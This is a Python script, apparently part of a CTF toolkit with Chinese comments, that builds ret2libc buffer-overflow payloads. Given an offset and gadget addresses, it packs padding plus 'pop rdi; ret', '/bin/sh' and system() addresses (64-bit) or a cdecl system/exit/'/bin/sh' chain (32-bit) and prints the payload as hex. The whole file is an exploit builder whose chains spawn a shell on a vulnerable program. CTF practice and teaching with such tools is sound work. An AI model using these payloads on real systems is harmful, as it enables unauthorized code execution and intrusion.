#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""rop_chain_builder.py — 溢出 payload 构造器：padding + ret2libc 链（CTFkit · Pwn 扩展原创）

  --mode ret2libc64   padding + pop_rdi + (ret) + binsh + system    （需要 --pop-rdi --binsh --system；--ret 可选，对齐用）
  --mode ret2libc32   32 位 cdecl：padding + system + 返回地址(exit) + binsh（--exit 可选，默认 0xdeadbeef）

输出 payload 的 hex 与长度（小端打包），不联网、不执行。

用法示例：
    python scripts/pwn/rop_chain_builder.py --mode ret2libc64 --offset 40 --pop-rdi 0x4011f3 --ret 0x40101a --binsh 0x1b75aa --system 0x52290
    python scripts/pwn/rop_chain_builder.py --mode ret2libc32 --offset 44 --system 0x8049000 --binsh 0x804a040
"""
import argparse
import json
import struct
import sys


def num(s):
    s = (s or "").strip()
    return int(s, 16) if s.lower().startswith("0x") else int(s)


def main():
    ap = argparse.ArgumentParser(description="溢出 payload 构造器：padding + ret2libc 链（64 位 pop rdi 链 / 32 位 cdecl 链）",
                                 epilog="示例: rop_chain_builder.py --mode ret2libc64 --offset 40 --pop-rdi 0x4011f3 --binsh 0x1b75aa --system 0x52290")
    ap.add_argument("--mode", choices=["ret2libc64", "ret2libc32"], required=True)
    ap.add_argument("--offset", type=int, required=True, help="溢出偏移（padding 长度）")
    ap.add_argument("--pop-rdi", default="", help="64 位：pop rdi; ret 地址")
    ap.add_argument("--ret", default="", help="64 位：单 ret 地址（可选，栈对齐）")
    ap.add_argument("--binsh", default="", help="/bin/sh 字符串地址")
    ap.add_argument("--system", default="", help="system 地址")
    ap.add_argument("--exit", default="0xdeadbeef", help="32 位：system 返回后跳到哪（默认 0xdeadbeef）")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    if a.offset < 0 or a.offset > 65536:
        msg = "--offset 需在 0..65536"
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return 2
    pad = b"A" * a.offset
    if a.mode == "ret2libc64":
        if not (a.pop_rdi and a.binsh and a.system):
            msg = "ret2libc64 需要 --pop-rdi、--binsh、--system"
            print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
            return 2
        chain = [("pop_rdi", num(a.pop_rdi))]
        parts = ["pop rdi; ret"]
        if a.ret:
            chain.append(("ret", num(a.ret)))
            parts.append("ret")
        chain.append(("binsh", num(a.binsh)))
        parts.append("/bin/sh")
        chain.append(("system", num(a.system)))
        parts.append("system")
        body = b"".join(struct.pack("<Q", v) for _, v in chain)
        fmt = "Q"
        align_note = "" if a.ret else "（没给 --ret：若 system 里 movaps 崩，给个单 ret 地址做 16 字节对齐）"
    else:
        if not (a.binsh and a.system):
            msg = "ret2libc32 需要 --binsh、--system"
            print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
            return 2
        chain = [("system", num(a.system)), ("exit", num(a.exit)), ("binsh", num(a.binsh))]
        parts = ["system", "exit", "/bin/sh"]
        body = b"".join(struct.pack("<I", v) for _, v in chain)
        fmt = "I"
        align_note = ""
    payload = pad + body
    lines = [
        "[模式] %s，offset=%d" % (a.mode, a.offset),
        "[链] padding(%d) + %s" % (a.offset, " → ".join(parts)),
        "[payload 长度] %d 字节" % len(payload),
        "[payload hex] %s" % payload.hex(),
    ]
    if align_note:
        lines.append("[提示] " + align_note)
    out = {"ok": True, "mode": a.mode, "offset": a.offset, "chain": [{"name": n, "value": v} for n, v in chain],
           "hex": payload.hex(), "length": len(payload)}
    print(json.dumps(out, ensure_ascii=False, indent=1) if a.json else "\n".join(lines))
    return 0


if __name__ == "__main__":
    sys.exit(main())